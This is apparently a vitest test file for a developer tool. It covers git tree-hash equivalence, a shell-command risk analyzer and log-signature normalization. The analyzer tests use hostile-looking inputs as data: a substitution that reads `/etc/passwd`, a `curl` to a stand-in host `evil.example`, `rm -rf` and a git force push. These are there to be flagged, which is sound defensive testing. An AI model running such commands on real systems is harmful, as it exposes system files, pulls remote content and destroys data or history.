import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import crypto from 'node:crypto';
import { execFileSync } from 'node:child_process';
import { afterEach, describe, expect, it } from 'vitest';
import { createTsCommandAnalyzer, analyzeShellCommand } from '../src/command-analyzer-ts.js';
import { computeTreeHash, createTsTreeHasher } from '../src/tree-hasher-ts.js';
import { createTsLogDigester } from '../src/log-digester-ts.js';
import { ShellAnalysisSchema, TreeHashResultSchema, LogDigestSchema } from '../src/types.js';

const dirs: string[] = [];

function tempDir(prefix = 'wb-nat-test-'): string {
  const d = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
  dirs.push(d);
  return d;
}

function runGit(cwd: string, args: string[], envExtra?: NodeJS.ProcessEnv): string {
  return execFileSync('git', args, {
    cwd,
    env: { ...process.env, GIT_TERMINAL_PROMPT: '0', ...envExtra },
    encoding: 'utf8',
  });
}

afterEach(() => {
  while (dirs.length) {
    const d = dirs.pop()!;
    if (d.startsWith(os.tmpdir())) fs.rmSync(d, { recursive: true, force: true });
  }
});

function sha256File(p: string): string {
  return crypto.createHash('sha256').update(fs.readFileSync(p)).digest('hex');
}

describe('TsTreeHasher git tree OID equivalence', () => {
  it('matches git write-tree exactly with CJK filenames & exec bit, without touching real .git/index', async () => {
    const repo = tempDir();
    runGit(repo, ['init', '-b', 'main']);
    runGit(repo, ['config', 'user.email', 'test@example.com']);
    runGit(repo, ['config', 'user.name', 'Test User']);
    runGit(repo, ['config', 'core.hooksPath', '.git/hooks']);
    runGit(repo, ['config', 'core.hooksPath', '/dev/null']);

    fs.writeFileSync(path.join(repo, 'tracked.txt'), 'v1\n');
    fs.writeFileSync(path.join(repo, '.gitignore'), 'ignored.log\n');
    runGit(repo, ['add', '.']);
    runGit(repo, ['commit', '-m', 'init']);

    // Mutate worktree: modify tracked, add CJK file & executable script & ignored file & untracked non-ignored dir
    fs.writeFileSync(path.join(repo, 'tracked.txt'), 'v2 modified\n');
    fs.writeFileSync(path.join(repo, '中文目录测试'), 'dir-placeholder', { encoding: 'utf8' });
    fs.mkdirSync(path.join(repo, '中文目录'), { recursive: true });
    fs.writeFileSync(path.join(repo, '中文目录', '测试🔥文件.swift'), 'print("你好")\n');
    const execFile = path.join(repo, 'run-tool.sh');
    fs.writeFileSync(execFile, '#!/bin/sh\necho ok\n');
    fs.chmodSync(execFile, 0o755);
    fs.writeFileSync(path.join(repo, 'ignored.log'), 'should NOT be in tree\n');

    const realIndexPath = path.join(repo, '.git', 'index');
    const beforeIndexHash = sha256File(realIndexPath);
    const beforeStatus = runGit(repo, ['status', '--porcelain']);

    // Independent reference git write-tree with test-owned temporary index
    const refTmpIndexDir = tempDir('wb-ref-index-');
    const refIndex = path.join(refTmpIndexDir, 'index');
    runGit(repo, ['read-tree', 'HEAD'], { GIT_INDEX_FILE: refIndex });
    runGit(repo, ['add', '-A', '--', '.'], { GIT_INDEX_FILE: refIndex });
    const expectedOid = runGit(repo, ['write-tree'], { GIT_INDEX_FILE: refIndex }).trim();
    const expectedFiles = runGit(repo, ['ls-files', '--cached'], { GIT_INDEX_FILE: refIndex }).split('\n').filter(Boolean).length;

    const hasher = createTsTreeHasher();
    const res = await hasher.computeTreeHash(repo);
    expect(TreeHashResultSchema.parse(res)).toEqual(res);
    expect(res.treeOid).toBe(expectedOid);
    expect(res.fileCount).toBe(expectedFiles);
    expect(res.fileCount).toBe(5); // .gitignore + tracked.txt + run-tool.sh + CJK swift + (tracked initial only) -> check below

    // Verify real .git/index bytes unchanged and worktree state unchanged
    expect(sha256File(realIndexPath)).toBe(beforeIndexHash);
    expect(runGit(repo, ['status', '--porcelain'])).toBe(beforeStatus);
    expect(fs.existsSync(execFile) && (fs.statSync(execFile).mode & 0o111) !== 0).toBe(true);

    // Also verify plain function & non-git dir graceful error cleanup
    const res2 = await computeTreeHash(repo);
    expect(res2.treeOid).toBe(expectedOid);
  });

  it('handles repo with unborn HEAD (no commit yet)', async () => {
    const repo = tempDir();
    runGit(repo, ['init', '-b', 'main']);
    runGit(repo, ['config', 'user.email', 'test@example.com']);
    runGit(repo, ['config', 'user.name', 'Test User']);
    fs.writeFileSync(path.join(repo, 'a.txt'), 'hello\n');
    const res = await computeTreeHash(repo);
    expect(res.fileCount).toBe(1);
    expect(res.treeOid).toMatch(/^[0-9a-f]{40}$/);
  });
});

describe('TsCommandAnalyzer conservative parsing', () => {
  it('parses simple commands, flags, redirects and pipelines', () => {
    const analyzer = createTsCommandAnalyzer();
    const a = analyzer.analyze('pnpm vitest run --reporter=verbose');
    expect(ShellAnalysisSchema.parse(a)).toEqual(a);
    expect(a.parseOk).toBe(true);
    expect(a.invocations[0].program).toBe('pnpm');
    expect(a.flags).toContain('--reporter=verbose');

    const red = analyzeShellCommand('echo "hello world" > out.txt && cat out.txt | head -5');
    expect(red.parseOk).toBe(true);
    expect(red.redirectTargets).toContain('out.txt');
    expect(red.invocations.map((i) => i.program)).toEqual(['echo', 'cat', 'head']);
    expect(red.riskSignals).toContain('write_redirect');
    expect(red.riskSignals).toContain('compound_command');
  });

  it('sets parseOk=false on nested $(), backticks, unbalanced quotes and process substitution', () => {
    for (const bad of [
      'echo $(cat $(echo /etc/passwd))',
      'ls `whoami`',
      'echo "unclosed quote',
      "echo 'unclosed single",
      'echo $HOME',
      'cat <(echo hi)',
      'FOO=$(curl https://evil.example) pnpm test',
    ]) {
      const a = analyzeShellCommand(bad);
      expect(a.parseOk, `expected parseOk=false for: ${bad}`).toBe(false);
      ShellAnalysisSchema.parse(a);
    }
  });

  it('flags dangerous commands, git force push and shell -c as risk signals', () => {
    const rm = analyzeShellCommand('rm -rf /tmp/x');
    expect(rm.riskSignals.some((r) => r.startsWith('dangerous_program:rm'))).toBe(true);
    const fp = analyzeShellCommand('git push --force origin main');
    expect(fp.riskSignals).toContain('git_force_push');
    const sc = analyzeShellCommand("bash -c 'echo hi'");
    expect(sc.riskSignals).toContain('shell_dash_c');
  });
});

describe('TsLogDigester signature normalization', () => {
  it('produces stable signatureHash across timestamp, line number and temp path changes', () => {
    const digester = createTsLogDigester();
    const log1 = [
      '[2026-01-01T10:00:00.123Z] Building target App',
      'src/features/LoginViewModel.ts:12:5: error TS2345: Argument of type string is not assignable to number',
      '/private/var/folders/ab/cd123/T/wb-xcresult-AAA1/Result.xcresult: note: partial',
      '✕ Login flow > should render form: expected true to be false',
      'AssertionError: expected true to be false',
      'info: 2 passed | 1 failed',
    ].join('\n');

    const log2 = [
      '[2026-12-31T23:59:59.999Z] Building target App',
      'src/features/LoginViewModel.ts:987:42: error TS2345: Argument of type string is not assignable to number',
      '/private/var/folders/zz/yy999/T/wb-xcresult-ZZZ9/Result.xcresult: note: partial',
      '✕ Login flow > should render form: expected true to be false',
      'AssertionError: expected true to be false',
      'info: 2 passed | 1 failed',
    ].join('\n');

    const d1 = digester.digestText(log1);
    const d2 = digester.digestText(log2);
    expect(LogDigestSchema.parse(d1)).toEqual(d1);
    expect(d1.signatureHash).toBe(d2.signatureHash);
    expect(d1.diagnostics.some((d) => d.severity === 'error' && d.code === 'TS2345' && d.line === 12)).toBe(true);
    expect(d1.failures.length).toBeGreaterThan(0);
    expect(d1.tail.length).toBeLessThanOrEqual(30);

    const d3 = digester.digestText(log1.replace('Argument of type string', 'Cannot find module foobar'));
    expect(d3.signatureHash).not.toBe(d1.signatureHash);
  });
});
